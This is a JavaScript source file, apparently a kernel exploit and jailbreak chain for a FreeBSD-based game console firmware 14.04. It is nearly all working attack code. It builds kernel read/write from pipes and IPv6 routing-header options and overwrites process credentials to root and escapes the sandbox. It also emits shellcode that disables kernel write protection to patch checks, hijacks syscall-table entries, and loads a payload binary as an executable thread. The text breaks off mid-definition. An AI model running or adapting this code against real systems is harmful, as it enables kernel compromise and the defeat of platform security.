//#region Constants
const PAGE_SIZE = 0x4000;
const UCRED_SIZE = 0x168;
const KQUEUE_SIZE = 0x120;
const TCP_INFO_SIZE = 0xec;

const F_SETFL = 4;
const O_RDWR = 2;
const O_NONBLOCK = 4;
const O_CREAT = 0x200;
const FIOSETOWN = 0x8004667c;

const AF_UNIX = 1;
const AF_INET = 2;
const AF_ROUTE = 17;
const AF_INET6 = 28;
const SOCK_STREAM = 1;
const SOCK_DGRAM = 2;
const SOCK_RAW = 3;
const SOL_SOCKET = 0xffff;
const SO_REUSEADDR = 4;
const SO_LINGER = 0x80;
const SO_SNDBUF = 0x1001;

const IPPROTO_TCP = 6;
const IPPROTO_UDP = 17;
const IPPROTO_IPV6 = 41;

const TCP_INFO = 32;
const TCPS_ESTABLISHED = 4;

const IPV6_2292PKTOPTIONS = 25;
const IPV6_PKTINFO = 46;
const IPV6_NEXTHOP = 48;
const IPV6_RTHDR = 51;
const IPV6_TCLASS = 61;

const RTP = 0x100;
const RTP_SET = 1;
const CPU_WHICH_TID = 1;
const CPU_LEVEL_WHICH = 3;
const RTP_PRIO_REALTIME = 2;

const PROT_READ = 1;
const PROT_WRITE = 2;
const PROT_EXEC = 4;
const MAP_SHARED = 1;
const MAP_PRIVATE = 2;
const MAP_FIXED = 0x10;
const MAP_ANONYMOUS = 0x1000;

const SYSCORE_AUTHID = new BInt('0x4800000000000007');

const master_pipe = new Array(2);
const victim_pipe = new Array(2);

let spray_rthdr0_len = undefined;
let spray_rthdr0_addr = undefined;
let leak_rthdr0_addr = undefined;

let fdt_ofiles = undefined;
let allproc = undefined;

let kv = undefined;

fn.pthread_create = new NativeFunction(webkit_base.add(impl.wk_pthread_create), 'number');
fn.pthread_join = new NativeFunction(webkit_base.add(impl.wk_pthread_join), 'number');

fn.read = new NativeFunction(0x3, 'bint');
fn.write = new NativeFunction(0x4, 'bint');
fn.open = new NativeFunction(0x5, 'number');
fn.close = new NativeFunction(0x6, 'number');
fn.setuid = new NativeFunction(0x17, 'number');
fn.ioctl = new NativeFunction(0x36, 'number');
fn.munmap = new NativeFunction(0x49, 'number');
fn.mprotect = new NativeFunction(0x4a, 'number');
fn.madvise = new NativeFunction(0x4b, 'number');
fn.fcntl = new NativeFunction(0x5c, 'number');
fn.socket = new NativeFunction(0x61, 'number');
fn.connect = new NativeFunction(0x62, 'number');
fn.getuid = new NativeFunction(0x18, 'number');
fn.socketpair = new NativeFunction(0x87, 'number');
fn.setsockopt = new NativeFunction(0x69, 'number');
fn.getsockopt = new NativeFunction(0x76, 'number');
fn.sysctl = new NativeFunction(0xca, 'number');
fn.sched_yield = new NativeFunction(0x14b, 'number');
fn.rtprio_thread = new NativeFunction(0x1d2, 'number');
fn.cpuset_setaffinity = new NativeFunction(0x1e8, 'number');
fn.mmap = new NativeFunction(0x1dd, 'bint');
fn.mname = new NativeFunction(0x24c, 'number');

// 14.04 does not guarantee these two stubs in libkernel. Resolve on first
// use so a missing stub is a named failure in the payload phase instead of a
// kernel.js load error that kills the run before the exploit starts.
function lazy_syscall(id, ret) {
  let target;

  return {
    invoke(...args) {
      target = target ?? new NativeFunction(id, ret);
      return target.invoke(...args);
    },
    get addr() {
      target = target ?? new NativeFunction(id, ret);
      return target.addr;
    },
  };
}

fn.jitshm_create = lazy_syscall(0x215, 'number');
fn.kexec = lazy_syscall(0x295, 'number');
//#endregion
//#region Classes
class KernelView extends DataView {
  constructor(master_pipe, victim_pipe) {
    super(new ArrayBuffer(8));

    if (!Array.isArray(master_pipe) || master_pipe.length !== 2) {
      throw new Error('pipe should have 2 fds for r/w');
    }

    if (!Array.isArray(victim_pipe) || victim_pipe.length !== 2) {
      throw new Error('pipe should have 2 fds for r/w');
    }

    this.master_pipe = master_pipe.slice();
    this.victim_pipe = victim_pipe.slice();

    if (fn.fcntl.invoke(this.master_pipe[0], F_SETFL, O_NONBLOCK) === -1) {
      throw new SyscallError(`Unable to fcntl fd ${this.master_pipe[0]}`);
    }

    if (fn.fcntl.invoke(this.master_pipe[1], F_SETFL, O_NONBLOCK) === -1) {
      throw new SyscallError(`Unable to fcntl fd ${this.master_pipe[1]}`);
    }

    if (fn.fcntl.invoke(this.victim_pipe[0], F_SETFL, O_NONBLOCK) === -1) {
      throw new SyscallError(`Unable to fcntl fd ${this.victim_pipe[0]}`);
    }

    if (fn.fcntl.invoke(this.victim_pipe[1], F_SETFL, O_NONBLOCK) === -1) {
      throw new SyscallError(`Unable to fcntl fd ${this.victim_pipe[1]}`);
    }

    this.pipe_buf = pipebuf.new();
    this.pipe_buf.size = PAGE_SIZE;
  }

  free() {
    mem.free(this.pipe_buf.addr);
  }

  get dv_backing() {
    return this.buffer.data();
  }

  get pipe_backing() {
    return this.pipe_buf.buffer;
  }

  set pipe_backing(addr) {
    if (addr.eq(0)) {
      throw new Error('Empty addr !!');
    }

    this.pipe_buf.buffer = addr;
  }

  get pipe_count() {
    return this.pipe_buf.cnt;
  }

  set pipe_count(count) {
    if (count < 0 && count > 0xffffffff) {
      throw new RangeError(`count ${count} out of range !!`);
    }

    this.pipe_buf.cnt = count;
  }

  flush() {
    if (fn.write.invoke(this.master_pipe[1], this.pipe_buf.addr, pipebuf.sizeof) === -1n) {
      throw new SyscallError(`Unable to write to fd ${this.master_pipe[1]} !!`);
    }

    if (fn.read.invoke(this.master_pipe[0], this.pipe_buf.addr, pipebuf.sizeof) === -1n) {
      throw new SyscallError(`Unable to read from fd ${this.master_pipe[0]} !!`);
    }
  }

  kread(dst, src, size) {
    this.pipe_backing = src;
    this.pipe_count = size;
    this.flush();

    const n = fn.read.invoke(this.victim_pipe[0], dst, size);
    if (n.eq(-1)) {
      throw new SyscallError(`Unable to read from fd ${this.victim_pipe[0]} !!`);
    }

    return n;
  }

  kwrite(dst, src, size) {
    this.pipe_backing = dst;
    this.pipe_count = size;
    this.flush();

    const n = fn.write.invoke(this.victim_pipe[1], src, size);
    if (n.eq(-1)) {
      throw new SyscallError(`Unable to write to fd ${this.victim_pipe[1]} !!`);
    }

    return n;
  }

  getFloat32(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 4);

    return super.getFloat32(0, littleEndian);
  }

  getFloat64(byteOffset, littleEndian = false) {
    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 8);

    return super.getFloat64(0, littleEndian);
  }

  getInt8(byteOffset) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 1);

    return super.getInt8(0);
  }

  getInt16(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 2);

    return super.getInt16(0, littleEndian);
  }

  getInt32(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 4);

    return super.getInt32(0, littleEndian);
  }

  getUint8(byteOffset) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 1);

    return super.getUint8(0);
  }

  getUint16(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 2);

    return super.getUint16(0, littleEndian);
  }

  getUint32(byteOffset, littleEndian = false) {
    super.setBInt(0, 0, true);

    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 4);

    return super.getUint32(0, littleEndian);
  }

  getBInt(byteOffset, littleEndian = false) {
    this.kread(this.dv_backing, this.pipe_backing.add(byteOffset), 8);

    return super.getBInt(0, littleEndian);
  }

  setFloat32(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setFloat32(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 4);
  }

  setFloat64(byteOffset, value, littleEndian = false) {
    super.setFloat64(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 8);
  }

  setInt8(byteOffset, value) {
    super.setBInt(0, 0, true);
    super.setInt8(0, value);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 1);
  }

  setInt16(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setInt16(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 2);
  }

  setInt32(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setInt32(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 4);
  }

  setUint8(byteOffset, value) {
    super.setBInt(0, 0, true);
    super.setUint8(0, value);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 1);
  }

  setUint16(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setUint16(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 2);
  }

  setUint32(byteOffset, value, littleEndian = false) {
    super.setBInt(0, 0, true);
    super.setUint32(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 4);
  }

  setBInt(byteOffset, value, littleEndian = false) {
    super.setBInt(0, value, littleEndian);

    this.kwrite(this.pipe_backing.add(byteOffset), this.dv_backing, 8);
  }
}
//#endregion
//#region Functions
function pin_to_core(core) {
  const mask = cpuset.new();

  mask.bits0 = 1 << core;

  if (fn.cpuset_setaffinity.invoke(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, cpuset.sizeof, mask.addr) === -1) {
    throw new SyscallError(`Unable to setaffinity to core ${core}`);
  }

  mem.free(mask.addr);
}

function set_rtprio(value) {
  const prio = rtprio.new();

  prio.type = RTP_PRIO_REALTIME;
  prio.prio = value;

  if (fn.rtprio_thread.invoke(RTP_SET, 0, prio.addr) === -1) {
    throw new SyscallError(`Unable to set priority to ${value}`);
  }

  mem.free(prio.addr);
}

function build_rthdr(addr, size) {
  mem.bset(addr, size);

  const rthdr0 = ip6_rthdr0.new(addr);

  const in6_count = Math.floor((size - ip6_rthdr0.sizeof) / in6_addr.sizeof);

  rthdr0.ip6r0_nxt = 0;
  rthdr0.ip6r0_len = in6_count * 2;
  rthdr0.ip6r0_type = 0;
  rthdr0.ip6r0_segleft = in6_count;

  return ip6_rthdr0.sizeof + in6_addr.sizeof * in6_count;
}

function get_rthdr(sock, size) {
  const leak_rthdr0_len_addr = mem.alloc(4);
  arw.view(leak_rthdr0_len_addr).setInt32(0, size, true);

  if (fn.getsockopt.invoke(sock, IPPROTO_IPV6, IPV6_RTHDR, leak_rthdr0_addr, leak_rthdr0_len_addr) === -1) {
    throw new SyscallError(`Unable to get socket option for fd ${sock} !!`);
  }

  const leak_rthdr0_len = arw.view(leak_rthdr0_len_addr).getInt32(0, true);

  mem.free(leak_rthdr0_len_addr);

  return leak_rthdr0_len;
}

function set_rthdr(sock) {
  if (fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_RTHDR, spray_rthdr0_addr, spray_rthdr0_len) === -1) {
    throw new SyscallError(`Unable to set socket option for fd ${sock} !!`);
  }
}

function free_rthdr(sock) {
  if (fn.setsockopt.invoke(sock, IPPROTO_IPV6, IPV6_RTHDR, 0, 0) === -1) {
    throw new SyscallError(`Unable to set socket option for fd ${sock} !!`);
  }
}

function make_socket(domain, type, protocol = 0) {
  const sock = fn.socket.invoke(domain, type, protocol);
  if (sock === -1) {
    throw new SyscallError('Unable to create socket !!');
  }

  return sock;
}

function make_socketpair(domain, type, protocol = 0) {
  const pair_addr = mem.alloc(8);

  if (fn.socketpair.invoke(domain, type, protocol, pair_addr) === -1) {
    throw new SyscallError('Unable to create socket pair !!');
  }

  const sock0 = arw.view(pair_addr).getInt32(0, true);
  const sock1 = arw.view(pair_addr).getInt32(4, true);

  mem.free(pair_addr);

  return [sock0, sock1];
}

function make_karw_pipe() {
  [master_pipe[0], master_pipe[1]] = make_pipe();
  [victim_pipe[0], victim_pipe[1]] = make_pipe();

  logger.debug(`master_pipe: ${master_pipe}`);
  logger.debug(`victim_pipe: ${victim_pipe}`);
}

function free_karw_pipe() {
  if (kv === undefined) {
    for (const fd of master_pipe) {
      if (!Number.isFinite(fd) || fd === 0) {
        continue;
      }

      if (fn.close.invoke(fd) === -1) {
        throw new SyscallError(`Unable to close fd ${fd} !!`);
      }
    }

    for (const fd of victim_pipe) {
      if (!Number.isFinite(fd) || fd === 0) {
        continue;
      }

      if (fn.close.invoke(fd) === -1) {
        throw new SyscallError(`Unable to close fd ${fd} !!`);
      }
    }
  }
}

function name2oid(name) {
  if (typeof name !== 'string') {
    throw new Error('Not a string !!');
  }

  if (name.length === 0) {
    throw new Error('Empty string !!');
  }

  const parts = name.split('.');
  if (parts.some((part) => part.trim().length === 0)) {
    throw new Error('Invalid format !!');
  }

  const oid = new Uint32Array([0, 3]); // sysctl.name2oid
  const mib = new Uint32Array(parts.length);

  const mib_len = mem.alloc(8);
  arw.view(mib_len).setUint32(0, mib.byteLength, true);

  if (fn.sysctl.invoke(oid.buffer.data(), oid.length, mib.buffer.data(), mib_len, name, name.length) === -1) {
    throw new SyscallError('Unable to sysctl !!');
  }

  mem.free(mib_len);

  return mib;
}

function oidfmt(oid) {
  if (oid.length === 0) {
    throw new Error('Empty oid !!');
  }

  const oid2kind = new Uint32Array([0, 4, ...oid]); // sysctl.oidfmt
  const out = new Uint32Array(2);

  const out_len = mem.alloc(8);
  arw.view(out_len).setUint32(0, out.byteLength, true);

  logger.debug(oid2kind.hex());

  if (fn.sysctl.invoke(oid2kind.buffer.data(), oid2kind.length, out.buffer.data(), out_len, 0, 0) === -1) {
    throw new SyscallError('Unable to sysctl !!');
  }

  return { kind: out[0], fmt: String.fromCharCode(out[1]) };
}

function kview(addr) {
  if (kv === undefined) {
    throw new Error('Empty kv !!');
  }

  if (kv.pipe_backing !== addr) {
    kv.pipe_backing = addr;
  }

  return kv;
}

function fget(fd) {
  return kview(fdt_ofiles).getBInt(fd * k_filedesc_sizeof, true);
}

function fput(fd, fp) {
  return kview(fdt_ofiles).getBInt(fd * k_filedesc_sizeof, fp, true);
}

function fhold(fp) {
  const f_count = kview(fp).getInt32(0x28, true);
  kview(fp).setInt32(0x28, f_count + 1, true);
}

function get_in6p_outputopts(fd) {
  const fp = fget(fd);
  const f_data = kview(fp).getBInt(0, true);
  const so_pcb = kview(f_data).getBInt(0x18, true);
  return kview(so_pcb).getBInt(k_in6p_outputopts, true); // in6p_outputopts
}

function get_pktinfo_from_so(fd) {
  return kview(get_in6p_outputopts(fd)).getBInt(0x10, true); // ip6po_pktinfo
}

function get_rthdr_from_so(fd) {
  return kview(get_in6p_outputopts(fd)).getBInt(k_ip6po_rthdr, true); // ip6po_rthdr
}

function remove_pktinfo_from_so(fd) {
  kview(get_in6p_outputopts(fd)).setBInt(0x10, 0, true); // ip6po_pktinfo
}

function remove_rthdr_from_so(fd) {
  kview(get_in6p_outputopts(fd)).setBInt(k_ip6po_rthdr, 0, true); // ip6po_rthdr
}

function inc_karw_pipe_refcnt() {
  fhold(fget(master_pipe[0]));
  fhold(fget(master_pipe[1]));
  fhold(fget(victim_pipe[0]));
  fhold(fget(victim_pipe[1]));
}

function pfind(pid) {
  let p = kview(allproc).getBInt(0, true);
  while (p.neq(0)) {
    const p_pid = kview(p).getInt32(k_proc_pid, true);
    if (p_pid === pid) break;

    p = kview(p).getBInt(0, true); // p_list.le_next
  }

  return p;
}

function find_all_proc() {
  if (allproc !== undefined) {
    return;
  }

  logger.info('Finding allproc...');

  const tmp_pipe = make_pipe();

  try {
    const pid = fn.getpid.invoke();
    const pid_addr = mem.alloc(4);
    arw.view(pid_addr).setInt32(0, pid, true);

    if (fn.ioctl.invoke(tmp_pipe[0], FIOSETOWN, pid_addr) === -1) {
      throw new SyscallError(`Unable to ioctl fd ${tmp_pipe[0]} !!`);
    }

    mem.free(pid_addr);

    const fp = fget(tmp_pipe[0]);
    const f_data = kview(fp).getBInt(0, true);
    const pipe_sigio = kview(f_data).getBInt(k_pipe_sigio, true);
    let p = kview(pipe_sigio).getBInt(0, true);

    const mask = new BInt('0xffffffff00000000');
    while (p.and(mask).neq(mask)) {
      p = kview(p).getBInt(8, true); // p_list.le_prev
    }

    allproc = p;
    logger.info(`allproc: ${allproc}`);
  } finally {
    for (const fd of tmp_pipe) {
      if (fd === 0) {
        continue;
      }

      if (fn.close.invoke(fd) === -1) {
        throw new SyscallError(`Unable to close fd ${fd} !!`);
      }
    }
  }
}

function jailbreak() {
  logger.info('Initiate jailbreak...');

  const p = pfind(fn.getpid.invoke());
  const kp = pfind(0);

  // Patch credentials and capabilities
  const p_ucred = kview(p).getBInt(0x40, true);
  const kp_ucred = kview(kp).getBInt(0x40, true);

  const prison0 = kview(kp_ucred).getBInt(0x30, true);

  kview(p_ucred).setInt32(0x04, 0, true); // cr_uid
  kview(p_ucred).setInt32(0x08, 0, true); // cr_ruid
  kview(p_ucred).setInt32(0x0c, 0, true); // cr_svuid
  kview(p_ucred).setInt32(0x10, 1, true); // cr_ngroups
  kview(p_ucred).setInt32(0x14, 0, true); // cr_rgid
  kview(p_ucred).setInt32(0x18, 0, true); // cr_svgid
  kview(p_ucred).setBInt(0x30, prison0, true); // cr_prison
  kview(p_ucred).setBInt(0x58, SYSCORE_AUTHID, true); // cr_sceAuthId
  kview(p_ucred).setBInt(0x60, -1, true); // cr_sceCaps[1]
  kview(p_ucred).setBInt(0x68, -1, true); // cr_sceCaps[0]
  kview(p_ucred).setUint8(0x83, 0x80); // cr_sceAttr[0]

  patch_proc(p, kp);

  logger.info('Achieved jailbreak !!');
}

//#region 14.04 SploitHEN payload phase
// Kernel patch set is byte-for-byte afterglow's 14.04 list, re-verified
// against kernel-14.04.bin (sha256:02a24fef..., base 0xffffffffca688000,
// RVA == file offset). Clamp immediates turn 0x33 into 0x37 so mprotect(7)
// and executable mmap survive the maxprot clamp.
const SHEN14_HEN_URL = 'hen1404.bin';
const SHEN14_HEN_SIZE = 542528;
const SHEN14_SYSENT_BASE = 0x1102b70;
const SHEN14_CLAMP = [0x1fae4a, 0x1fae4d];
const SHEN14_PATCHES = [
  [0x0000acd, [0x76], [0xeb], 'bcopy'],
  [0x02bda0d, [0x76], [0xeb], 'bzero'],
  [0x02bda51, [0x76], [0xeb], 'pagezero'],
  [0x02bdacd, [0x76], [0xeb], 'memcpy'],
  [0x02bdb11, [0x76], [0xeb], 'pagecopy'],
  [0x02bdb93, [0x76], [0xeb], 'copyin'],
  [0x02be16d, [0x76], [0xeb], 'copyinstr'],
  [0x02be23d, [0x76], [0xeb], 'copystr'],
  [0x01bfd35, [0x0f, 0x85], [0xeb, 0x04], 'dlsym first check'],
  [0x01bfd3f, [0x0f, 0x84], [0xeb, 0x04], 'dlsym second check'],
  [0x01bff0f, [0x0f, 0x84], [0x90, 0xe9], 'dlsym nop and jump'],
  [0x01bf76e, [0x0f, 0x84], [0x90, 0xe9], 'load_prx'],
  [0x01c00da, [0x0f, 0x82], [0x90, 0xe9], 'dlsym open'],
  [0x0628ac4, [0x74, 0x07], [0xeb, 0x00], 'self verification'],
  [0x06293af, [0x75, 0x41], [0xeb, 0x00], 'delayed panic on suspend'],
];

function shen14_read(addr, len) {
  const ab = new ArrayBuffer(len);
  kv.kread(ab.data(), addr, len);
  return new Uint8Array(ab);
}

function shen14_eq(u8, want) {
  if (u8.length !== want.length) {
    return false;
  }

  for (let i = 0; i < want.length; i++) {
    if (u8[i] !== want[i]) {
      return false;
    }
  }

  return true;
}

function shen14_hex(u8) {
  return Array.from(u8, (x) => x.toString(16).padStart(2, '0')).join('');
}

function shen14_stub(id) {
  try {
    return get_syscall(id);
  } catch (e) {
    return undefined;
  }
}

function shen14_preflight() {
  const clamp = [];

  for (const off of SHEN14_CLAMP) {
    const site = kernel_base.add(off);
    const b = shen14_read(site, 1)[0];

    if (b !== 0x33) {
      throw new Error(`clamp site ${site} holds 0x${b.toString(16)}, expected 0x33`);
    }

    clamp.push(site);
  }

  const todo = [];
  let already = 0;

  for (const [off, oldB, newB, name] of SHEN14_PATCHES) {
    const site = kernel_base.add(off);
    const cur = shen14_read(site, oldB.length);

    if (shen14_eq(cur, oldB)) {
      todo.push([site, newB]);
    } else if (shen14_eq(cur, newB)) {
      already++;
    } else {
      throw new Error(`${name} at ${site} reads ${shen14_hex(cur)}, expected ${shen14_hex(oldB)}`);
    }
  }

  const entry = kernel_base.add(impl.k_sysent_661);
  const base = kernel_base.add(SHEN14_SYSENT_BASE);

  if (entry.sub(base).lo !== 661 * 0x30) {
    throw new Error('sysent layout mismatch: k_sysent_661 is not base + 661 entries');
  }

  const narg = kview(entry).getUint32(0, true);
  const call = kview(entry).getBInt(8, true);
  const thrcnt = kview(entry).getUint32(0x2c, true);

  if (call.hi !== kernel_base.hi) {
    throw new Error(`sysent[661].sy_call ${call} is outside the kernel`);
  }

  const handler = call.sub(kernel_base);

  logger.info(`[7b] sysent[661] narg=${narg} handler=+0x${handler.lo.toString(16)} thrcnt=${thrcnt}`);

  if (narg !== 4 || thrcnt !== 1 || handler.lo >= 0x2000000) {
    throw new Error('sysent[661] does not match the 14.04 dump (narg 4, handler in .text, thrcnt 1)');
  }

  logger.info(`[7b] preflight PASS: clamp 2/2, ${todo.length} patch sites to write, ${already} already patched`);

  return { clamp, todo };
}

function shen14_shellcode(clamp, todo) {
  const out = [];
  const u8 = (b) => out.push(b & 0xff);
  const u16 = (w) => {
    u8(w);
    u8(w >>> 8);
  };
  const u32 = (w) => {
    u16(w & 0xffff);
    u16(w >>> 16);
  };
  const u64 = (v) => {
    u32(v.lo);
    u32(v.hi);
  };

  const writes = [];
  for (const site of clamp) {
    writes.push([site, [0x37]]);
  }
  for (const [site, bytes] of todo) {
    if (bytes.length < 1 || bytes.length > 2) {
      throw new Error('patcher only encodes 1- and 2-byte stores');
    }
    writes.push([site, bytes]);
  }

  u8(0x53); // push rbx
  u8(0x0f); u8(0x20); u8(0xc0); // mov rax, cr0
  u8(0x48); u8(0x89); u8(0xc3); // mov rbx, rax
  u8(0x48); u8(0x25); u32(0xfffeffff); // and rax, ~0x10000 (clear WP)
  u8(0x0f); u8(0x22); u8(0xc0); // mov cr0, rax

  for (const [site, bytes] of writes) {
    u8(0x48); u8(0xb8); u64(site); // mov rax, imm64

    if (bytes.length === 1) {
      u8(0xc6); u8(0x00); u8(bytes[0]); // mov byte [rax], imm8
    } else {
      u8(0x66); u8(0xc7); u8(0x00); u16(bytes[0] | (bytes[1] << 8)); // mov word [rax], imm16
    }
  }

  u8(0x0f); u8(0x22); u8(0xc3); // mov cr0, rbx (restore WP)
  u8(0x48); u8(0x89); u8(0xd8); // mov rax, rbx
  u8(0x5b); // pop rbx
  u8(0x31); u8(0xc0); // xor eax, eax
  u8(0xc3); // ret

  return Uint8Array.from(out);
}

function shen14_jitmap(shellcode) {
  const size = shellcode.length.alignUp(PAGE_SIZE);
  const create = shen14_stub(0x215);

  if (create === undefined) {
    throw new Error('no libkernel stub for syscall 533 (jitshm_create)');
  }

  const fd = new NativeFunction(create, 'number').invoke(0, size, 7);
  if (fd === -1) {
    throw new Error(`jitshm_create(0, 0x${size.toString(16)}, 7) failed`);
  }

  const mapped = fn.mmap.invoke(0, size, 7, MAP_SHARED, fd, 0);
  if (mapped.eq(-1)) {
    throw new Error(`mmap of jitshm fd ${fd} failed`);
  }

  mem.copy(mapped, shellcode.buffer.data(), shellcode.length);

  const back = shen14_read(mapped, shellcode.length);
  for (let i = 0; i < shellcode.length; i++) {
    if (back[i] !== shellcode[i]) {
      throw new Error(`shellcode copy mismatch at 0x${i.toString(16)}`);
    }
  }

  logger.info(`[k] patcher shellcode ${shellcode.length} B at ${mapped}, rwx (fd ${fd})`);

  return mapped;
}

function shen14_ring0(mapped) {
  const sysent = kernel_base.add(impl.k_sysent_661);
  const saved = kview(sysent).getBInt(8, true);

  kview(sysent).setBInt(8, mapped, true);

  const via661 = shen14_stub(0x295);
  let ret;

  if (via661 !== undefined) {
    ret = new NativeFunction(via661, 'number').invoke(0);
  } else {
    // 661 stub missing: borrow sysent[24] (getuid, dump narg 0) whose stub
    // was resolved at load. Same dispatch path, one call, restored after.
    const getuid_entry = kernel_base.add(SHEN14_SYSENT_BASE + 24 * 0x30);
    const saved_getuid = kview(getuid_entry).getBInt(8, true);

    kview(getuid_entry).setBInt(8, mapped, true);
    ret = fn.getuid.invoke();
    kview(getuid_entry).setBInt(8, saved_getuid, true);
  }

  kview(sysent).setBInt(8, saved, true);

  logger.info(`[k] ring0 patcher ran through ${via661 !== undefined ? 'syscall 661' : 'sysent[24]'}, rc ${ret}`);

  return ret;
}

function shen14_verify(clamp) {
  let done = 0;

  for (const [off, oldB, newB, name] of SHEN14_PATCHES) {
    const cur = shen14_read(kernel_base.add(off), newB.length);

    if (shen14_eq(cur, newB)) {
      done++;
    } else {
      logger.error(`[8] ${name} reads ${shen14_hex(cur)}, expected ${shen14_hex(newB)}`);
    }
  }

  let clamp_ok = true;
  for (const site of clamp) {
    if (shen14_read(site, 1)[0] !== 0x37) {
      clamp_ok = false;
    }
  }

  logger.info(`[8] ${done} of ${SHEN14_PATCHES.length} kernel patches in place, clamp ${clamp_ok ? '0x37' : 'NOT patched'}`);

  return done === SHEN14_PATCHES.length && clamp_ok;
}

async function shen14_load_hen() {
  const bin = await load_file(SHEN14_HEN_URL);

  if (bin.length !== SHEN14_HEN_SIZE) {
    throw new Error(`${SHEN14_HEN_URL} is ${bin.length} bytes, expected ${SHEN14_HEN_SIZE}`);
  }

  if (bin[0] !== 0xe9) {
    throw new Error(`${SHEN14_HEN_URL} starts with 0x${bin[0].toString(16)}, not a raw jmp payload`);
  }

  logger.info(`[p] ${SHEN14_HEN_URL}: ${bin.length} bytes, raw payload confirmed`);

  const size = bin.length.alignUp(PAGE_SIZE);
  const entry = fn.mmap.invoke(0, size, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);

  if (entry.eq(-1)) {
    throw new Error('mmap of the payload failed');
  }

  mem.copy(entry, bin.buffer.data(), bin.length);

  const back = shen14_read(entry, bin.length);
  for (let i = 0; i < bin.length; i++) {
    if (back[i] !== bin[i]) {
      throw new Error(`payload copy mismatch at 0x${i.toString(16)}`);
    }
  }

  logger.info(`[p] ${bin.length} bytes copied to ${entry}, readback clean`);

  if (fn.mprotect.invoke(entry, size, PROT_READ | PROT_WRITE | PROT_EXEC) === -1) {
    throw new Error('mprotect rwx on the payload failed (clamp patch did not take)');
  }

  logger.info('[p] payload page is rwx');

  const slot = webkit_base.add(impl.wk___imp_pthread_create);
  const create_addr = arw.view(slot).getBInt(0, true);

  if (create_addr.hi !== libkernel_base.hi) {
    throw new Error(`slot ${slot} holds ${create_addr}, not inside libkernel ${libkernel_base}`);
  }

  const d = create_addr.sub(libkernel_base);
  if (d.lo === 0 || d.lo > 0x400000) {
    throw new Error(`slot ${slot} holds libkernel +0x${d.lo.toString(16)}, outside the module`);
  }

  logger.info(`[p] pthread_create at ${create_addr} = libkernel +0x${d.lo.toString(16)}`);

  const create = new NativeFunction(create_addr, 'number');
  const thr = mem.alloc(8);
  arw.view(thr).setBInt(0, 0, true);

  const rc = create.invoke(thr, 0, entry, 0);
  const handle = arw.view(thr).getBInt(0, true);
  const started = rc === 0 && handle.neq(0);

  logger.info(`[p] ${bin.length} bytes at ${entry}, thread rc=${rc}${started ? ' -- running' : ' -- did NOT start'}`);

  return started;
}

async function sploithen_14() {
  logger.info('===SPLOITHEN 14.04===');

  let clamp;

  try {
    const pre = shen14_preflight();
    clamp = pre.clamp;

    const shellcode = shen14_shellcode(pre.clamp, pre.todo);
    const mapped = shen14_jitmap(shellcode);

    shen14_ring0(mapped);

    if (!shen14_verify(clamp)) {
      logger.error('[8] kernel patch readback failed, payload not loaded');
      logger.info('===END===');
      return;
    }
  } catch (error) {
    logger.error(`[7b] ${error.message}`);
    logger.error('[7b] kernel patch pass aborted, payload not loaded');
    logger.info('===END===');
    return;
  }

  try {
    await shen14_load_hen();
  } catch (error) {
    logger.error(`[p] ${error.message}`);
  }

  logger.info('===END===');
}
//#endregion

async function kernel_main() {
  logger.info('===KERNEL===');

  // Check the current WebKit process credentials before starting the exploit.
  // FreeBSD syscall 24 (0x18) is getuid().
  let currentUid = -1;
  try {
    currentUid = fn.getuid.invoke();
  } catch (error) {
    logger.debug(`getuid check failed; continuing normal exploit flow: ${error.message || error}`);
  }

  if (currentUid === 0) {
    logger.info('System is already jailbroken (uid 0). Skipping kernel exploit.');
    logger.info('===END===');
    return;
  }

  logger.info(`Current UID is ${currentUid}. Starting kernel exploit.`);
  await exploit();

  find_all_proc();

  // Keep the original post-exploit privilege check and jailbreak path unchanged.
  if (fn.setuid.invoke(0) === -1) {
    jailbreak();

    notify('Jailbroken !!');

    if (version.major === 14 && version.minor >= 4) {
      await sploithen_14();
    } else {
      await post_jailbreak();
    }
  }

  logger.info('===END===');
}
//#endregion
//#region Structs
const cpuset = new Struct('cpuset', [
  { type: 'Uint64', name: 'bits0' },
  { type: 'Uint64', name: 'bits1' },
]);

const rtprio = new Struct('rtprio', [
  { type: 'Uint16', name: 'type' },
  { type: 'Uint16', name: 'prio' },
]);

const in6_addr = new Struct('in6_addr', [{ type: 'Uint8', name: 's6_addr', count: 16 }]);

const ip6_rthdr0 = new Struct('ip6_rthdr0', [
  { type: 'Uint8', name: 'ip6r0_nxt' },
  { type: 'Uint8', name: 'ip6r0_len' },
  { type: 'Uint8', name: 'ip6r0_type' },
  { type: 'Uint8', name: 'ip6r0_segleft' },
  { type: 'Uint32', name: 'ip6r0_reserved' },
]);

const sockaddr_in = new Struct('sockaddr_in', [
  { type: 'Uint8', name: 'sin_len' },
